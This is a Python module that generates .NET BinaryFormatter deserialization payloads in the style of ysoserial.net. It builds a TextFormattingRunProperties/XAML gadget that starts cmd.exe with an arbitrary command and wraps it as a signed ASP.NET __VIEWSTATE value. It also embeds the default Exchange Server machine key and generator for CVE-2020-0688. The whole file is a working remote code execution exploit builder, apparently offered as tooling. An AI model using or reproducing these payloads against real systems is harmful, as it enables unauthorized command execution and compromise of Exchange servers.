"""MS-NRBF BinaryFormatter serialization and .NET gadget chains.

Implements the record layout used by ysoserial.net so payloads can be built
on any platform without .NET tooling:

* ``TextFormattingRunProperties`` -> ``System.Windows.Markup.XamlReader``
  gadget for ASP.NET ViewState deserialization (CVE-2020-0688).
* ``ObjectStateFormatter`` (LosFormatter) and BinaryFormatter wrappers.
* ``System.UnitySerializationHolder`` helper used by the XAML loader gadget.
"""

from __future__ import annotations

import struct
from dataclasses import dataclass, field
from typing import Sequence

from .utils import xml_escape

# Record types (MS-NRBF 2.1.2.1)
RECORD_HEADER = 0x00
RECORD_CLASS_WITH_ID = 0x01
RECORD_SYSTEM_CLASS_WITH_MEMBERS = 0x02
RECORD_CLASS_WITH_MEMBERS = 0x03
RECORD_SYSTEM_CLASS_WITH_MEMBERS_AND_TYPES = 0x04
RECORD_CLASS_WITH_MEMBERS_AND_TYPES = 0x05
RECORD_BINARY_OBJECT_STRING = 0x06
RECORD_BINARY_ARRAY = 0x07
RECORD_MEMBER_PRIMITIVE_TYPED = 0x08
RECORD_MEMBER_REFERENCE = 0x09
RECORD_OBJECT_NULL = 0x0A
RECORD_MESSAGE_END = 0x0B
RECORD_BINARY_LIBRARY = 0x0C
RECORD_OBJECT_NULL_MULTIPLE_256 = 0x0D
RECORD_OBJECT_NULL_MULTIPLE = 0x0E
RECORD_ARRAY_SINGLE_PRIMITIVE = 0x0F
RECORD_ARRAY_SINGLE_OBJECT = 0x10
RECORD_ARRAY_SINGLE_STRING = 0x11

# BinaryTypeEnum (MS-NRBF 2.1.2.2)
BT_PRIMITIVE = 0
BT_STRING = 1
BT_OBJECT = 2
BT_SYSTEM_CLASS = 3
BT_CLASS = 4
BT_OBJECT_ARRAY = 5
BT_STRING_ARRAY = 6
BT_PRIMITIVE_ARRAY = 7

# PrimitiveTypeEnum (MS-NRBF 2.1.2.3)
PT_BOOLEAN = 1
PT_BYTE = 2
PT_CHAR = 3
PT_DECIMAL = 5
PT_DOUBLE = 6
PT_INT16 = 7
PT_INT32 = 8
PT_INT64 = 9
PT_SBYTE = 10
PT_SINGLE = 11
PT_TIMESPAN = 12
PT_DATETIME = 13
PT_UINT16 = 14
PT_UINT32 = 15
PT_UINT64 = 16
PT_NULL = 17
PT_STRING = 18

_PT_FORMATS = {
    PT_BOOLEAN: "<?",
    PT_BYTE: "<B",
    PT_CHAR: "<H",
    PT_DOUBLE: "<d",
    PT_INT16: "<h",
    PT_INT32: "<i",
    PT_INT64: "<q",
    PT_SBYTE: "<b",
    PT_SINGLE: "<f",
    PT_TIMESPAN: "<q",
    PT_DATETIME: "<q",
    PT_UINT16: "<H",
    PT_UINT32: "<I",
    PT_UINT64: "<Q",
}

POWERSHELL_EDITOR = (
    "Microsoft.PowerShell.Editor, Version=3.0.0.0, Culture=neutral, "
    "PublicKeyToken=31bf3856ad364e35"
)
TEXT_FORMATTING_CLASS = "Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties"
XAMLREADER_TYPE = "System.Windows.Markup.XamlReader"
XAMLREADER_ASSEMBLY = (
    "PresentationFramework, Version=4.0.0.0, Culture=neutral, "
    "PublicKeyToken=31bf3856ad364e35"
)


# ---------------------------------------------------------------------------
# Primitives
# ---------------------------------------------------------------------------


def encode_7bit_int(value: int) -> bytes:
    if value < 0:
        raise ValueError("7-bit ints must be non-negative")
    out = bytearray()
    while value > 0:
        byte = value & 0x7F
        value >>= 7
        if value:
            byte |= 0x80
        out.append(byte)
    if not out:
        out.append(0)
    return bytes(out)


def lp_string(value: str) -> bytes:
    data = value.encode("utf-8")
    return encode_7bit_int(len(data)) + data


def i32(value: int) -> bytes:
    return struct.pack("<i", value)


def primitive(pt: int, value) -> bytes:
    if pt == PT_NULL:
        return b""
    if pt == PT_STRING:
        return lp_string(str(value))
    fmt = _PT_FORMATS.get(pt)
    if fmt is None:
        raise ValueError(f"unsupported primitive type {pt}")
    return struct.pack(fmt, value)


# ---------------------------------------------------------------------------
# Records
# ---------------------------------------------------------------------------


@dataclass
class ClassInfo:
    obj_id: int
    name: str
    member_names: list[str] = field(default_factory=list)

    def encode(self) -> bytes:
        out = i32(self.obj_id) + lp_string(self.name) + i32(len(self.member_names))
        for name in self.member_names:
            out += lp_string(name)
        return out


@dataclass
class MemberTypeInfo:
    enums: list[int]
    additional: list[tuple[int, object]] = field(default_factory=list)

    def encode(self) -> bytes:
        out = bytes(self.enums)
        for info in self.additional:
            kind, value = info
            if kind == BT_PRIMITIVE:
                out += bytes([int(value)])
            elif kind == BT_SYSTEM_CLASS:
                out += lp_string(str(value))
            elif kind == BT_CLASS:
                type_name, library_id = value  # type: ignore[misc]
                out += lp_string(type_name) + i32(library_id)
            elif kind == BT_PRIMITIVE_ARRAY:
                out += bytes([int(value)])
            else:
                raise ValueError(f"no additional info encoding for {kind}")
        return out


def header(root_id: int = 1, header_id: int = -1) -> bytes:
    return bytes([RECORD_HEADER]) + i32(root_id) + i32(header_id) + i32(1) + i32(0)


def binary_library(library_id: int, name: str) -> bytes:
    return bytes([RECORD_BINARY_LIBRARY]) + i32(library_id) + lp_string(name)


def binary_object_string(obj_id: int, value: str) -> bytes:
    return bytes([RECORD_BINARY_OBJECT_STRING]) + i32(obj_id) + lp_string(value)


def member_reference(obj_id: int) -> bytes:
    return bytes([RECORD_MEMBER_REFERENCE]) + i32(obj_id)


def object_null() -> bytes:
    return bytes([RECORD_OBJECT_NULL])


def message_end() -> bytes:
    return bytes([RECORD_MESSAGE_END])


def class_with_members_and_types(
    class_info: ClassInfo,
    member_type_info: MemberTypeInfo,
    library_id: int,
    member_values: Sequence[bytes],
) -> bytes:
    if len(member_values) != len(class_info.member_names):
        raise ValueError("member value count does not match the class info")
    out = (
        bytes([RECORD_CLASS_WITH_MEMBERS_AND_TYPES])
        + class_info.encode()
        + member_type_info.encode()
        + i32(library_id)
    )
    for value in member_values:
        out += value
    return out


def system_class_with_members_and_types(
    class_info: ClassInfo,
    member_type_info: MemberTypeInfo,
    member_values: Sequence[bytes],
) -> bytes:
    if len(member_values) != len(class_info.member_names):
        raise ValueError("member value count does not match the class info")
    out = bytes([RECORD_SYSTEM_CLASS_WITH_MEMBERS_AND_TYPES]) + class_info.encode() + member_type_info.encode()
    for value in member_values:
        out += value
    return out


# ---------------------------------------------------------------------------
# Gadget chains
# ---------------------------------------------------------------------------


def xaml_process_start(command: str, *, shell: str = "cmd.exe", arguments_prefix: str = "/c ") -> str:
    """XAML that starts a process through ObjectDataProvider."""

    return (
        '<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"'
        ' xmlns:X="http://schemas.microsoft.com/winfx/2006/xaml"'
        ' xmlns:S="clr-namespace:System;assembly=mscorlib"'
        ' xmlns:D="clr-namespace:System.Diagnostics;assembly=system">'
        '<ObjectDataProvider X:Key="" ObjectType="{X:Type D:Process}" MethodName="Start">'
        "<ObjectDataProvider.MethodParameters>"
        f"<S:String>{xml_escape(shell)}</S:String>"
        f"<S:String>{arguments_prefix}{xml_escape(command)}</S:String>"
        "</ObjectDataProvider.MethodParameters>"
        "</ObjectDataProvider>"
        "</ResourceDictionary>"
    )


def text_formatting_run_properties(command: str, *, shell: str = "cmd.exe") -> bytes:
    """BinaryFormatter stream for the TextFormattingRunProperties gadget."""

    xaml = xaml_process_start(command, shell=shell)
    library = binary_library(2, POWERSHELL_EDITOR)
    class_record = class_with_members_and_types(
        ClassInfo(1, TEXT_FORMATTING_CLASS, ["ForegroundBrush"]),
        MemberTypeInfo([BT_STRING]),
        library_id=2,
        member_values=[binary_object_string(3, xaml)],
    )
    return header(1, -1) + library + class_record + message_end()


def unity_serialization_holder_type(type_name: str, assembly_name: str) -> bytes:
    """BinaryFormatter stream that deserializes to a ``System.Type`` instance.

    Used by the XAML loader gadget: the *Type* object for ``XamlReader`` is
    reconstructed through ``System.UnitySerializationHolder`` (UnityType 4).
    """
    class_record = system_class_with_members_and_types(
        ClassInfo(1, "System.UnitySerializationHolder", ["Data", "UnityType", "AssemblyName"]),
        MemberTypeInfo([BT_STRING, BT_PRIMITIVE, BT_STRING], additional=[(BT_PRIMITIVE, PT_INT32)]),
        [
            binary_object_string(2, type_name),
            primitive(PT_INT32, 4),
            binary_object_string(3, assembly_name),
        ],
    )
    return header(1, -1) + class_record + message_end()


# ---------------------------------------------------------------------------
# Formatters
# ---------------------------------------------------------------------------

LOS_MARKER = b"\xff\x01"
LOS_TOKEN_BINARY_SERIALIZED = 0x32


def los_formatter(stream: bytes) -> bytes:
    """Wrap a BinaryFormatter stream the way ``ObjectStateFormatter`` does."""
    return LOS_MARKER + bytes([LOS_TOKEN_BINARY_SERIALIZED]) + encode_7bit_int(len(stream)) + stream


def binary_formatter(stream: bytes) -> bytes:
    return stream


def viewstate_payload(command: str, *, shell: str = "cmd.exe") -> bytes:
    """LosFormatter payload suitable for the ASP.NET ``__VIEWSTATE`` field."""
    return los_formatter(text_formatting_run_properties(command, shell=shell))


def compute_viewstate_signature(validation_key: bytes, generator_hex: str, session_id: str, payload: bytes) -> bytes:
    """Recreate ASP.NET's HMAC-SHA1 over ViewState for a known machine key."""
    import hashlib
    import hmac

    generator = bytes.fromhex(generator_hex)
    # ASP.NET feeds the ViewStateGenerator as a little-endian DWORD whose bytes
    # are then consumed in big-endian order; mirroring Metasploit/ysoserial.net.
    mac_key = struct.pack(">I", struct.unpack("<I", generator.ljust(4, b"\x00")[:4])[0])
    mac_key += session_id.encode("utf-16-le")
    return hmac.new(validation_key, payload + mac_key, hashlib.sha1).digest()


def build_viewstate(
    command: str,
    *,
    validation_key: bytes,
    generator_hex: str = "B97B4E27",
    session_id: str = "",
    shell: str = "cmd.exe",
) -> str:
    """Return the base64 ``__VIEWSTATE`` value for CVE-2020-0688."""
    import base64

    payload = viewstate_payload(command, shell=shell)
    signature = compute_viewstate_signature(validation_key, generator_hex, session_id, payload)
    return base64.b64encode(payload + signature).decode()


# Default static machine keys shipped with Exchange Server (CVE-2020-0688).
DEFAULT_VALIDATION_KEY = bytes.fromhex("CB2721ABDAF8E9DC516D621D8B8BF13A2C9E8689A25303BF")
DEFAULT_GENERATOR = "B97B4E27"
